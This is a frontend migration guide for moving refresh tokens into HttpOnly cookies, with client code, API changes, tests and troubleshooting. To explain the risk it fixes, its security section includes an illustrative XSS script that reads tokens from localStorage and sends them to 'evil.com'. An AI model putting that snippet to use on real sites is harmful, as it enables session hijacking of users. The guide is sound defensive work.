# HttpOnly Cookies Migration Guide - Frontend Integration

**Date:** October 10, 2025
**Related Story:** Story 4 (HttpOnly Refresh Token Cookies)
**Breaking Changes:** Yes - Authentication flow modified
**Status:** Required for production deployment

---

## Table of Contents

1. [Overview](#overview)
2. [What Changed](#what-changed)
3. [Why This Matters](#why-this-matters)
4. [Migration Steps](#migration-steps)
5. [API Changes](#api-changes)
6. [Code Examples](#code-examples)
7. [Testing](#testing)
8. [Common Issues](#common-issues)
9. [Security Considerations](#security-considerations)

---

## Overview

The backend has implemented **HttpOnly Secure cookies** for refresh tokens (Story 4) to prevent XSS attacks from stealing long-lived authentication tokens. This is a **breaking change** that requires frontend modifications.

### Key Changes

- ✅ **Refresh tokens are now in HttpOnly cookies** (not JSON responses)
- ✅ **Login endpoint no longer returns `refresh_token` in JSON**
- ✅ **Refresh endpoint reads token from cookie automatically**
- ✅ **New `/auth/logout` endpoint clears the cookie**
- ✅ **Frontend must use `credentials: 'include'` in fetch/axios**

### Migration Urgency

**HIGH PRIORITY** - The authentication system is broken without these changes. Users will be forced to re-login every 15 minutes (access token expiry) because token refresh will fail.

---

## What Changed

### Before (Old Implementation)

```javascript
// ❌ OLD - Login response included refresh token in JSON
const response = await fetch('/api/v1/auth/login', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ username, password })
});

const data = await response.json();
// {
//   "access_token": "eyJ...",
//   "refresh_token": "eyJ...",  // ❌ This is removed
//   "token_type": "bearer"
// }

// Store tokens in localStorage (INSECURE)
localStorage.setItem('access_token', data.access_token);
localStorage.setItem('refresh_token', data.refresh_token);  // ❌ No longer provided

// ❌ OLD - Refresh endpoint required token in request body
const refreshResponse = await fetch('/api/v1/auth/refresh', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({
    refresh_token: localStorage.getItem('refresh_token')  // ❌ No longer works
  })
});
```

### After (New Implementation)

```javascript
// ✅ NEW - Login sets refresh token as HttpOnly cookie
const response = await fetch('/api/v1/auth/login', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  credentials: 'include',  // ✅ Required to receive cookies
  body: JSON.stringify({ username, password })
});

const data = await response.json();
// {
//   "access_token": "eyJ...",
//   "token_type": "bearer"
// }
// Refresh token is in Set-Cookie header (browser handles automatically)

// Store only access token (refresh token in cookie)
localStorage.setItem('access_token', data.access_token);
// ✅ No refresh_token in localStorage

// ✅ NEW - Refresh endpoint reads token from cookie automatically
const refreshResponse = await fetch('/api/v1/auth/refresh', {
  method: 'POST',
  credentials: 'include'  // ✅ Browser sends cookie automatically
});
// No request body needed - cookie sent automatically

// ✅ NEW - Logout clears the cookie
await fetch('/api/v1/auth/logout', {
  method: 'POST',
  credentials: 'include'
});
localStorage.removeItem('access_token');
```

---

## Why This Matters

### Security Problem (Before)

```
User visits malicious site → Injected XSS script runs:
<script>
  // Steal tokens from localStorage
  const accessToken = localStorage.getItem('access_token');
  const refreshToken = localStorage.getItem('refresh_token');  // 30-day validity!
  
  // Send to attacker
  fetch('https://evil.com/steal', {
    method: 'POST',
    body: JSON.stringify({ accessToken, refreshToken })
  });
</script>

Attacker now has:
- Access token (15 minutes validity)
- Refresh token (30 days validity)
→ Attacker can maintain access for 30 days!
```

### Security Solution (After)

```
User visits malicious site → Injected XSS script runs:
<script>
  // Try to steal tokens
  const accessToken = localStorage.getItem('access_token');  // ✅ Still stolen
  const refreshToken = localStorage.getItem('refresh_token');  // ❌ Returns null
  
  // Try to access cookie
  const cookies = document.cookie;  // ❌ Empty (HttpOnly blocks JavaScript)
</script>

Attacker has:
- Access token (15 minutes validity)
- NO refresh token (in HttpOnly cookie, JavaScript cannot access)
→ Attacker loses access after 15 minutes!
```

**Impact:** Even if XSS vulnerability exists, session hijacking is limited to 15 minutes instead of 30 days.

---

## Migration Steps

### Step 1: Update API Client Configuration

#### Option A: Fetch API (Native)

```javascript
// src/api/client.js

const API_BASE_URL = import.meta.env.VITE_API_URL || 'http://localhost:8000';

export async function apiRequest(endpoint, options = {}) {
  const url = `${API_BASE_URL}${endpoint}`;
  
  const config = {
    ...options,
    credentials: 'include',  // ✅ CRITICAL: Required for cookies
    headers: {
      'Content-Type': 'application/json',
      ...options.headers
    }
  };
  
  // Add access token if available
  const accessToken = localStorage.getItem('access_token');
  if (accessToken) {
    config.headers['Authorization'] = `Bearer ${accessToken}`;
  }
  
  const response = await fetch(url, config);
  
  // Handle token expiration
  if (response.status === 401) {
    // Try to refresh token
    const refreshed = await refreshAccessToken();
    if (refreshed) {
      // Retry original request with new token
      config.headers['Authorization'] = `Bearer ${localStorage.getItem('access_token')}`;
      return fetch(url, config);
    } else {
      // Redirect to login
      window.location.href = '/login';
    }
  }
  
  return response;
}
```

#### Option B: Axios

```javascript
// src/api/client.js
import axios from 'axios';

const apiClient = axios.create({
  baseURL: import.meta.env.VITE_API_URL || 'http://localhost:8000',
  withCredentials: true,  // ✅ CRITICAL: Required for cookies (equivalent to credentials: 'include')
  headers: {
    'Content-Type': 'application/json'
  }
});

// Request interceptor - Add access token
apiClient.interceptors.request.use(
  (config) => {
    const accessToken = localStorage.getItem('access_token');
    if (accessToken) {
      config.headers.Authorization = `Bearer ${accessToken}`;
    }
    return config;
  },
  (error) => Promise.reject(error)
);

// Response interceptor - Handle token expiration
apiClient.interceptors.response.use(
  (response) => response,
  async (error) => {
    const originalRequest = error.config;
    
    if (error.response?.status === 401 && !originalRequest._retry) {
      originalRequest._retry = true;
      
      try {
        // Try to refresh token
        await refreshAccessToken();
        
        // Retry original request with new token
        const accessToken = localStorage.getItem('access_token');
        originalRequest.headers.Authorization = `Bearer ${accessToken}`;
        return apiClient(originalRequest);
      } catch (refreshError) {
        // Redirect to login
        window.location.href = '/login';
        return Promise.reject(refreshError);
      }
    }
    
    return Promise.reject(error);
  }
);

export default apiClient;
```

### Step 2: Update Authentication Functions

```javascript
// src/api/auth.js

import { apiRequest } from './client';  // or use axios apiClient

/**
 * Login user and receive access token
 * Refresh token is automatically stored in HttpOnly cookie by browser
 */
export async function login(username, password) {
  const response = await apiRequest('/api/v1/auth/login', {
    method: 'POST',
    body: JSON.stringify({ username, password })
  });
  
  if (!response.ok) {
    const error = await response.json();
    throw new Error(error.detail || 'Login failed');
  }
  
  const data = await response.json();
  
  // Store only access token (refresh token in cookie)
  localStorage.setItem('access_token', data.access_token);
  
  return data;
}

/**
 * Refresh access token using HttpOnly cookie
 * No request body needed - cookie sent automatically
 */
export async function refreshAccessToken() {
  try {
    const response = await apiRequest('/api/v1/auth/refresh', {
      method: 'POST'
    });
    
    if (!response.ok) {
      throw new Error('Token refresh failed');
    }
    
    const data = await response.json();
    
    // Update access token
    localStorage.setItem('access_token', data.access_token);
    
    return true;
  } catch (error) {
    console.error('Token refresh failed:', error);
    return false;
  }
}

/**
 * Logout user and clear tokens
 * Backend clears HttpOnly cookie
 */
export async function logout() {
  try {
    // Call logout endpoint to clear cookie
    await apiRequest('/api/v1/auth/logout', {
      method: 'POST'
    });
  } catch (error) {
    console.error('Logout request failed:', error);
  } finally {
    // Always clear local storage
    localStorage.removeItem('access_token');
    
    // Redirect to login
    window.location.href = '/login';
  }
}

/**
 * Check if user is authenticated
 */
export function isAuthenticated() {
  return !!localStorage.getItem('access_token');
}
```

### Step 3: Update React Components (If Using React)

#### Login Component

```jsx
// src/components/Login.jsx
import { useState } from 'react';
import { login } from '../api/auth';

export function Login() {
  const [username, setUsername] = useState('');
  const [password, setPassword] = useState('');
  const [error, setError] = useState('');
  const [loading, setLoading] = useState(false);

  const handleSubmit = async (e) => {
    e.preventDefault();
    setError('');
    setLoading(true);

    try {
      await login(username, password);
      // Redirect to dashboard
      window.location.href = '/dashboard';
    } catch (err) {
      setError(err.message);
    } finally {
      setLoading(false);
    }
  };

  return (
    <form onSubmit={handleSubmit}>
      <input
        type="email"
        value={username}
        onChange={(e) => setUsername(e.target.value)}
        placeholder="Email"
        required
      />
      <input
        type="password"
        value={password}
        onChange={(e) => setPassword(e.target.value)}
        placeholder="Password"
        required
      />
      {error && <div className="error">{error}</div>}
      <button type="submit" disabled={loading}>
        {loading ? 'Logging in...' : 'Login'}
      </button>
    </form>
  );
}
```

#### Logout Component

```jsx
// src/components/Logout.jsx
import { logout } from '../api/auth';

export function LogoutButton() {
  const handleLogout = async () => {
    if (confirm('Are you sure you want to logout?')) {
      await logout();
    }
  };

  return (
    <button onClick={handleLogout}>
      Logout
    </button>
  );
}
```

### Step 4: Update Token Refresh Logic

```javascript
// src/utils/tokenRefresh.js

import { refreshAccessToken } from '../api/auth';

let refreshInterval = null;

/**
 * Start automatic token refresh
 * Refresh every 14 minutes (access token valid for 15 minutes)
 */
export function startTokenRefresh() {
  // Clear existing interval
  stopTokenRefresh();
  
  // Refresh every 14 minutes (840,000 ms)
  refreshInterval = setInterval(async () => {
    const success = await refreshAccessToken();
    if (!success) {
      // Stop interval if refresh fails
      stopTokenRefresh();
    }
  }, 14 * 60 * 1000);
}

/**
 * Stop automatic token refresh
 */
export function stopTokenRefresh() {
  if (refreshInterval) {
    clearInterval(refreshInterval);
    refreshInterval = null;
  }
}

// Usage in main application entry point
// src/main.jsx or src/App.jsx
import { startTokenRefresh, stopTokenRefresh } from './utils/tokenRefresh';
import { isAuthenticated } from './api/auth';

// Start refresh if user is authenticated
if (isAuthenticated()) {
  startTokenRefresh();
}

// Stop refresh on logout
window.addEventListener('beforeunload', () => {
  stopTokenRefresh();
});
```

### Step 5: Remove Old Refresh Token Logic

**Search and Remove:**

```javascript
// ❌ DELETE - These are no longer needed

// Remove refresh token from localStorage
localStorage.removeItem('refresh_token');

// Remove refresh token from state management (Redux/Zustand/etc.)
// Example: Redux
const authSlice = createSlice({
  name: 'auth',
  initialState: {
    accessToken: null,
    refreshToken: null  // ❌ DELETE this field
  }
});

// Remove any functions that manually handle refresh tokens
function setRefreshToken(token) {  // ❌ DELETE entire function
  localStorage.setItem('refresh_token', token);
}

// Remove refresh token from API request bodies
body: JSON.stringify({
  refresh_token: getRefreshToken()  // ❌ DELETE this
})
```

---

## API Changes

### Login Endpoint

**Endpoint:** `POST /api/v1/auth/login`

**Request:**
```json
{
  "username": "user@example.com",
  "password": "password123"
}
```

**Response:**
```json
{
  "access_token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...",
  "token_type": "bearer"
}
```

**Response Headers:**
```
Set-Cookie: refresh_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...; HttpOnly; Secure; SameSite=Strict; Max-Age=2592000; Path=/
```

**Changes:**
- ✅ Refresh token removed from JSON response
- ✅ Refresh token set as HttpOnly cookie
- ✅ Cookie attributes: HttpOnly, Secure, SameSite=Strict, 30-day expiry

### Refresh Endpoint

**Endpoint:** `POST /api/v1/auth/refresh`

**Request:**
```
No request body needed
Cookie header sent automatically by browser
```

**Response:**
```json
{
  "access_token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...",
  "token_type": "bearer"
}
```

**Response Headers:**
```
Set-Cookie: refresh_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...; HttpOnly; Secure; SameSite=Strict; Max-Age=2592000; Path=/
```

**Changes:**
- ❌ No longer accepts `refresh_token` in request body
- ✅ Reads refresh token from cookie automatically
- ✅ Returns new access token AND new refresh token cookie

**Error Response (No Cookie):**
```json
{
  "detail": "MISSING_REFRESH_TOKEN"
}
```
HTTP Status: 401

### Logout Endpoint (NEW)

**Endpoint:** `POST /api/v1/auth/logout`

**Request:**
```
No request body needed
Cookie header sent automatically by browser
```

**Response:**
```json
{
  "message": "Successfully logged out"
}
```

**Response Headers:**
```
Set-Cookie: refresh_token=; HttpOnly; Secure; SameSite=Strict; Max-Age=0; Path=/
```

**Purpose:**
- Clears refresh token cookie by setting Max-Age=0
- Invalidates the session

---

## Code Examples

### Complete Authentication Module

```javascript
// src/services/authService.js

class AuthService {
  constructor() {
    this.apiBaseUrl = import.meta.env.VITE_API_URL || 'http://localhost:8000';
    this.refreshInterval = null;
  }

  /**
   * Login user
   */
  async login(username, password) {
    const response = await fetch(`${this.apiBaseUrl}/api/v1/auth/login`, {
      method: 'POST',
      credentials: 'include',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ username, password })
    });

    if (!response.ok) {
      const error = await response.json();
      throw new Error(error.detail || 'Login failed');
    }

    const data = await response.json();
    localStorage.setItem('access_token', data.access_token);
    
    // Start automatic token refresh
    this.startTokenRefresh();
    
    return data;
  }

  /**
   * Logout user
   */
  async logout() {
    try {
      await fetch(`${this.apiBaseUrl}/api/v1/auth/logout`, {
        method: 'POST',
        credentials: 'include'
      });
    } catch (error) {
      console.error('Logout request failed:', error);
    } finally {
      localStorage.removeItem('access_token');
      this.stopTokenRefresh();
    }
  }

  /**
   * Refresh access token
   */
  async refreshAccessToken() {
    try {
      const response = await fetch(`${this.apiBaseUrl}/api/v1/auth/refresh`, {
        method: 'POST',
        credentials: 'include'
      });

      if (!response.ok) {
        throw new Error('Token refresh failed');
      }

      const data = await response.json();
      localStorage.setItem('access_token', data.access_token);
      return true;
    } catch (error) {
      console.error('Token refresh failed:', error);
      this.stopTokenRefresh();
      return false;
    }
  }

  /**
   * Start automatic token refresh (every 14 minutes)
   */
  startTokenRefresh() {
    this.stopTokenRefresh();
    this.refreshInterval = setInterval(() => {
      this.refreshAccessToken();
    }, 14 * 60 * 1000);
  }

  /**
   * Stop automatic token refresh
   */
  stopTokenRefresh() {
    if (this.refreshInterval) {
      clearInterval(this.refreshInterval);
      this.refreshInterval = null;
    }
  }

  /**
   * Get access token
   */
  getAccessToken() {
    return localStorage.getItem('access_token');
  }

  /**
   * Check if user is authenticated
   */
  isAuthenticated() {
    return !!this.getAccessToken();
  }

  /**
   * Make authenticated API request
   */
  async apiRequest(endpoint, options = {}) {
    const url = `${this.apiBaseUrl}${endpoint}`;
    
    const config = {
      ...options,
      credentials: 'include',
      headers: {
        'Content-Type': 'application/json',
        ...options.headers
      }
    };

    const accessToken = this.getAccessToken();
    if (accessToken) {
      config.headers['Authorization'] = `Bearer ${accessToken}`;
    }

    const response = await fetch(url, config);

    // Handle token expiration
    if (response.status === 401 && !options._retry) {
      const refreshed = await this.refreshAccessToken();
      if (refreshed) {
        // Retry with new token
        config.headers['Authorization'] = `Bearer ${this.getAccessToken()}`;
        return fetch(url, { ...config, _retry: true });
      } else {
        // Redirect to login
        window.location.href = '/login';
      }
    }

    return response;
  }
}

// Export singleton instance
export const authService = new AuthService();
```

### React Context Provider

```jsx
// src/contexts/AuthContext.jsx
import { createContext, useContext, useState, useEffect } from 'react';
import { authService } from '../services/authService';

const AuthContext = createContext(null);

export function AuthProvider({ children }) {
  const [user, setUser] = useState(null);
  const [loading, setLoading] = useState(true);

  useEffect(() => {
    // Check if user is authenticated on mount
    if (authService.isAuthenticated()) {
      // Start token refresh
      authService.startTokenRefresh();
      setUser({ authenticated: true });
    }
    setLoading(false);

    // Cleanup on unmount
    return () => {
      authService.stopTokenRefresh();
    };
  }, []);

  const login = async (username, password) => {
    const data = await authService.login(username, password);
    setUser({ authenticated: true, ...data });
    return data;
  };

  const logout = async () => {
    await authService.logout();
    setUser(null);
  };

  const value = {
    user,
    login,
    logout,
    isAuthenticated: authService.isAuthenticated()
  };

  if (loading) {
    return <div>Loading...</div>;
  }

  return (
    <AuthContext.Provider value={value}>
      {children}
    </AuthContext.Provider>
  );
}

export function useAuth() {
  const context = useContext(AuthContext);
  if (!context) {
    throw new Error('useAuth must be used within AuthProvider');
  }
  return context;
}
```

---

## Testing

### Manual Testing

1. **Test Login:**
   ```bash
   # Open browser DevTools (F12) → Application tab → Cookies
   # Login via frontend
   # Check for "refresh_token" cookie with HttpOnly flag
   ```

2. **Test Token Refresh:**
   ```bash
   # Wait 15 minutes (or modify access token expiry to 1 minute for testing)
   # Make API request
   # Check Network tab: should see automatic /refresh call
   # Check new access token in localStorage
   ```

3. **Test Logout:**
   ```bash
   # Click logout button
   # Check Application tab → Cookies
   # "refresh_token" cookie should be gone
   # localStorage should be empty
   ```

4. **Test Cookie Security:**
   ```bash
   # Open browser console
   # Try to access cookie:
   console.log(document.cookie);
   # Should NOT show refresh_token (HttpOnly blocks JavaScript access)
   ```

### Automated Tests (Jest + Testing Library)

```javascript
// src/services/__tests__/authService.test.js

import { authService } from '../authService';

// Mock fetch
global.fetch = jest.fn();

describe('AuthService', () => {
  beforeEach(() => {
    fetch.mockClear();
    localStorage.clear();
  });

  test('login stores access token', async () => {
    const mockResponse = {
      access_token: 'test_token_123',
      token_type: 'bearer'
    };

    fetch.mockResolvedValueOnce({
      ok: true,
      json: async () => mockResponse
    });

    await authService.login('user@example.com', 'password123');

    expect(localStorage.getItem('access_token')).toBe('test_token_123');
    expect(fetch).toHaveBeenCalledWith(
      expect.stringContaining('/auth/login'),
      expect.objectContaining({
        credentials: 'include'
      })
    );
  });

  test('logout clears access token', async () => {
    localStorage.setItem('access_token', 'test_token');

    fetch.mockResolvedValueOnce({ ok: true });

    await authService.logout();

    expect(localStorage.getItem('access_token')).toBeNull();
    expect(fetch).toHaveBeenCalledWith(
      expect.stringContaining('/auth/logout'),
      expect.objectContaining({
        credentials: 'include'
      })
    );
  });

  test('refreshAccessToken updates token', async () => {
    const mockResponse = {
      access_token: 'new_token_456',
      token_type: 'bearer'
    };

    fetch.mockResolvedValueOnce({
      ok: true,
      json: async () => mockResponse
    });

    const result = await authService.refreshAccessToken();

    expect(result).toBe(true);
    expect(localStorage.getItem('access_token')).toBe('new_token_456');
  });
});
```

---

## Common Issues

### Issue 1: Cookies Not Being Set

**Symptom:** Login succeeds but no refresh_token cookie visible in DevTools.

**Causes:**
- Missing `credentials: 'include'` in fetch
- Missing `withCredentials: true` in axios
- CORS configuration incorrect
- Testing on HTTP instead of HTTPS (Secure cookies require HTTPS)

**Solutions:**

```javascript
// ✅ Fetch - Always include credentials
fetch(url, {
  credentials: 'include'  // REQUIRED
});

// ✅ Axios - Enable withCredentials
axios.create({
  withCredentials: true  // REQUIRED
});

// ✅ CORS - Backend must allow credentials
// backend/app/main.py
app.add_middleware(
    CORSMiddleware,
    allow_origins=["http://localhost:3000"],
    allow_credentials=True,  # ✅ REQUIRED
    allow_methods=["*"],
    allow_headers=["*"]
)

// ✅ Local Development - Temporarily disable Secure flag
// backend/app/api/v1/auth.py
response.set_cookie(
    key="refresh_token",
    value=refresh_token,
    httponly=True,
    secure=False,  # Set to False for local HTTP testing
    samesite="lax",  # Can use "lax" for local testing
    max_age=30 * 24 * 60 * 60,
    path="/"
)
```

### Issue 2: Token Refresh Fails with 401

**Symptom:** `/api/v1/auth/refresh` returns `{"detail": "MISSING_REFRESH_TOKEN"}`.

**Causes:**
- Cookie not being sent with request
- Cookie expired (30 days)
- Cookie domain mismatch
- SameSite attribute blocking cookie

**Solutions:**

```javascript
// Check if credentials: 'include' is set
fetch('/api/v1/auth/refresh', {
  method: 'POST',
  credentials: 'include'  // ✅ MUST be present
});

// Check browser DevTools → Application → Cookies
// Verify refresh_token cookie exists and is not expired

// Check cookie domain matches request domain
// Cookie domain: api.todo-app.com
// Request domain: api.todo-app.com
// ✅ Must match exactly

// For local development, ensure frontend and backend on same port
// Or use proxy in vite.config.js:
export default {
  server: {
    proxy: {
      '/api': 'http://localhost:8000'
    }
  }
}
```

### Issue 3: Logout Doesn't Clear Cookie

**Symptom:** After logout, refresh_token cookie still visible in DevTools.

**Causes:**
- Not calling `/auth/logout` endpoint
- Only clearing localStorage (cookie not cleared)
- Cookie path mismatch

**Solutions:**

```javascript
// ✅ Always call logout endpoint
async function logout() {
  try {
    // Call backend to clear cookie
    await fetch('/api/v1/auth/logout', {
      method: 'POST',
      credentials: 'include'
    });
  } catch (error) {
    console.error('Logout failed:', error);
  } finally {
    // Always clear localStorage
    localStorage.removeItem('access_token');
    window.location.href = '/login';
  }
}

// ❌ WRONG - Only clearing localStorage
function logout() {
  localStorage.clear();  // Cookie still exists!
}
```

### Issue 4: CORS Errors

**Symptom:** Browser console shows "CORS policy: Credentials flag is true, but Access-Control-Allow-Credentials header is not present".

**Causes:**
- Backend CORS not configured for credentials
- Backend not allowing frontend origin

**Solutions:**

```python
# backend/app/main.py

from fastapi.middleware.cors import CORSMiddleware

app.add_middleware(
    CORSMiddleware,
    allow_origins=[
        "http://localhost:3000",  # Vite dev server
        "http://localhost:5173",  # Alternative Vite port
        "https://todo-app.com"    # Production frontend
    ],
    allow_credentials=True,  # ✅ REQUIRED for cookies
    allow_methods=["*"],
    allow_headers=["*"],
    expose_headers=["Set-Cookie"]  # ✅ Allow Set-Cookie header
)
```

---

## Security Considerations

### 1. Access Token Still in localStorage

**Risk:** Access tokens in localStorage can be stolen via XSS.

**Mitigation:**
- Access tokens have short expiry (15 minutes)
- Risk window is limited
- Refresh token (30 days) is protected in HttpOnly cookie
- Future: Consider storing access token in memory only

### 2. Automatic Token Refresh

**Risk:** Silent refresh can hide session expiration from user.

**Mitigation:**
- Show session expiration warning at 14 minutes
- Require explicit re-authentication for sensitive operations
- Log all refresh events for audit

```javascript
// Add session warning
let warningShown = false;

setInterval(() => {
  const tokenAge = Date.now() - lastRefreshTime;
  if (tokenAge > 14 * 60 * 1000 && !warningShown) {
    showWarning('Session expiring soon. Activity will keep you logged in.');
    warningShown = true;
  }
}, 60 * 1000);
```

### 3. HTTPS Requirement

**Risk:** Secure cookies only sent over HTTPS. Authentication breaks on HTTP.

**Mitigation:**
- Enforce HTTPS in production (Story 6)
- Use HSTS header to prevent downgrade attacks
- Local development: Disable Secure flag (environment variable)

```javascript
// Check if HTTPS is required
if (import.meta.env.PROD && window.location.protocol !== 'https:') {
  console.error('HTTPS required for authentication');
  window.location.href = `https://${window.location.host}${window.location.pathname}`;
}
```

### 4. SameSite Cookie Attribute

**Current:** `SameSite=Strict` (most secure)

**Tradeoff:**
- ✅ Best CSRF protection
- ❌ Cookie not sent on external links to your site
- ❌ OAuth redirects may fail

**Alternative:** `SameSite=Lax` (if needed)
- ✅ Cookie sent on top-level GET requests
- ✅ OAuth redirects work
- ⚠️ Slightly weaker CSRF protection (still good)

---

## Next Steps

1. ✅ Update API client with `credentials: 'include'`
2. ✅ Remove refresh token from localStorage and state management
3. ✅ Implement logout functionality
4. ✅ Add automatic token refresh
5. ✅ Test login/logout/refresh flows
6. ✅ Verify cookies in DevTools
7. ✅ Test CORS configuration
8. ✅ Prepare for HTTPS deployment (Story 6)

---

**Document Version:** 1.0
**Last Updated:** October 10, 2025
**Author:** Frontend Integration Team
**Related:** Story 4 (HttpOnly Cookies), CSRF Integration Guide
